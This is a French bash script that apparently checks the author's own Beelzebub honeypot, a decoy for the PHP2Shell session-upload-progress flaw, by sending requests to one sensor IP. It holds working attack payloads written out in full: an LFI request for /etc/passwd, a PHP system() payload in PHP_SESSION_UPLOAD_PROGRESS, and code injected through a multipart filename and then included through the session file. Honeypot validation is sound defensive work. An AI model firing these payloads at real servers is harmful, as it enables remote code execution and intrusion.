#!/usr/bin/env bash
# attaques_phpshell.sh - Vérification du honeypot Beelzebub "Archive Portal"
# (leurre CVE PHP2Shell / PHP_SESSION_UPLOAD_PROGRESS, endpoints du lab ikow/php2shell-poc)
# Cible unique : http://194.199.227.87 (sonde TPOT). Aucune autre cible.
# Note : les routes LLM (POST upload, injection session, LFI, fallback) prennent
# 2 a 20 s (modele qwen local) et sont limitees a 10 req / 60 s.

B=${1:-http://194.199.227.87}

echo "=============================================="
echo " 1. Statuts de toutes les routes statiques"
echo "=============================================="
for p in / /index.php /nosession.php /session_oom.php /app_serialize.php \
         /destruct_test.php /fatal.php /app/upload.php /api/endpoint.php \
         /phpinfo.php /upload.php /login.php /library /archive.env; do
  printf "%-22s %s\n" "$p" "$(curl -s -m 10 -o /dev/null -w '%{http_code}' "$B$p")"
done
# attendu : 200 partout sauf /session_oom.php et /fatal.php (500), /login.php POST (401).
# /library est une vraie route statique (200) ; /archive.env passe au fallback LLM (200 invente une page).

echo
echo "=============================================="
echo " 2. Contenu des pages cles"
echo "=============================================="
echo "--- page d'accueil ---"
curl -s -m 10 "$B/" | head -20
echo "--- faux phpinfo (cohérence PHP2Shell) ---"
curl -s -m 10 "$B/phpinfo.php" | grep -E "session.save_path|upload_progress.enabled|PHP Version|memory_limit"
# attendu : session.save_path=/tmp/sessions, upload_progress.enabled=On, PHP 8.2.34
echo "--- LFI statique (Warning include) ---"
curl -s -m 10 "$B/vuln.php"
echo "--- LFI avec query (sink LLM) ---"
curl -s -m 60 "$B/vuln.php?page=/etc/passwd" | head -c 400
echo
echo "--- OOM / fatal.php ---"
curl -s -m 10 "$B/fatal.php"
echo "--- api/endpoint.php ---"
curl -s -m 10 "$B/api/endpoint.php"
# attendu : {"status":"ok","handler":"php","classes":["Evil"],"session":"started"}

echo
echo "=============================================="
echo " 3. Payload PHP2Shell 'in the wild' (t[], sleep+echo 2701)"
echo "=============================================="
curl -s -m 60 -i "$B/upload.php" \
  -H "Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryT1sT" \
  --data-binary $'------WebKitFormBoundaryT1sT\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\n<?php system("sleep 6; echo 2701");?>\r\n------WebKitFormBoundaryT1sT\r\nContent-Disposition: form-data; name="t[]"; filename="x.php"\r\nContent-Type: application/octet-stream\r\n\r\ntest\r\n------WebKitFormBoundaryT1sT--\r\n'
# attendu : 200, sortie simulée contenant "2701"

echo
echo "=============================================="
echo " 4. Chaine A du PoC ikow : injection session + LFI"
echo "=============================================="
SID="exploit$(date +%s)"
echo "[*] PHPSESSID = $SID"
echo "--- 4a. injection de code PHP via filename multipart ---"
curl -s -m 60 "$B/index.php" \
  -H "Cookie: PHPSESSID=$SID" \
  -H "Content-Type: multipart/form-data; boundary=AAABBBCCC" \
  --data-binary $'--AAABBBCCC\r\nContent-Disposition: form-data; name="PHPSESSID"\r\n\r\n'"$SID"$'\r\n--AAABBBCCC\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\nx\r\n--AAABBBCCC\r\nContent-Disposition: form-data; name="f"; filename="<?php echo \'___START___\'; system(\'id\'); echo \'___END___\';?>"\r\n\r\nZ\r\n--AAABBBCCC--\r\n'
echo "--- 4b. trigger LFI sur le fichier de session ---"
curl -s -m 60 "$B/vuln.php?page=/tmp/sessions/sess_$SID"
# attendu (variable, echantillonnage LLM) : soit les marqueurs ___START___ + uid=33(www-data)
# + ___END___, soit le contenu serialise du fichier de session (upload_progress_...|a:4:{...}),
# ce qui est aussi realiste (include() affiche les donnees brutes de la session).

echo
echo "=============================================="
echo " 5. POST sur les autres sinks (LLM)"
echo "=============================================="
echo "--- POST /app/upload.php ---"
curl -s -m 60 -X POST "$B/app/upload.php" -d "PHP_SESSION_UPLOAD_PROGRESS=test"
echo
echo "--- POST /api/endpoint.php ---"
curl -s -m 60 -X POST "$B/api/endpoint.php" -d 'a=1'
echo

echo
echo "=============================================="
echo " 6. 404 statiques et fallback LLM"
echo "=============================================="
printf "%-16s %s\n" "/.env"        "$(curl -s -m 10 -o /dev/null -w '%{http_code}' "$B/.env")"
printf "%-16s %s\n" "/wp-login.php" "$(curl -s -m 60 -o /dev/null -w '%{http_code}' "$B/wp-login.php")"
echo "--- corps fallback (/wp-login.php) ---"
curl -s -m 60 "$B/wp-login.php" | head -c 300
echo

echo
echo "=============================================="
echo " Termine. Cotes sonde, log actif :"
echo "   /home/tsec/tpotce/beelzebub/log/beelzebub.json"
echo "   tail -3 ... | grep -o '\"RequestURI\":\"[^\"]*\"'"
echo "=============================================="
